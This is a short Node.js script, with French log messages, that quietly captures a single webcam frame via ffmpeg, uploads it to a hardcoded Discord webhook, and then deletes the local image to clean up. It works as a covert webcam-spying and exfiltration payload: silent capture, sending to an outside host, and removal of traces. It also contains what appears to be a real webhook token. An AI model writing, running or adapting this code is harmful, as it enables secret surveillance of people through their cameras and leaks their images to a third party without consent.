const axios = require('axios');
const FormData = require('form-data');
const fs = require('fs');
const path = require('path');
const { execSync } = require('child_process');

// ───── CONFIG ─────
const WEBHOOK_URL = 'https://discord.com/api/webhooks/1578522851277803614/x26yiGpxYgDvNO1GcgniXZAuXbGyO2xiNDL0W2s4_fZghYUyJmf2Us9xw9oGSaimi7No';
const IMAGE_PATH = path.join(__dirname, 'snap.jpg');
// ─────────────────

async function sendToWebhook(filePath, content = '📸 Webcam snapshot') {
  const form = new FormData();
  form.append('content', content);
  form.append('file', fs.createReadStream(filePath), {
    filename: path.basename(filePath),
    contentType: 'image/jpeg'
  });

  return axios.post(WEBHOOK_URL, form, {
    headers: form.getHeaders(),
    maxBodyLength: Infinity,
    timeout: 20000
  });
}

(async () => {
  try {
    console.log('[+] Ouverture caméra via ffmpeg...');
    
    // Utilisation de ffmpeg pour capturer 1 image
    execSync(`ffmpeg -f video4linux2 -i /dev/video0 -vframes 1 -y "${IMAGE_PATH}"`, { stdio: 'ignore' });
    
    const size = fs.statSync(IMAGE_PATH).size;
    if (size < 1024) throw new Error('Fichier trop petit, caméra inaccessible.');

    console.log(`[+] Image capturée : ${size} octets`);
    console.log('[+] Envoi au webhook...');
    
    const res = await sendToWebhook(IMAGE_PATH);
    console.log(`[+] Envoyé. Status : ${res.status}`);

    fs.unlinkSync(IMAGE_PATH);
    console.log('[+] Nettoyage terminé.');
  } catch (e) {
    console.error('[-] Erreur :', e.message);
  }
})();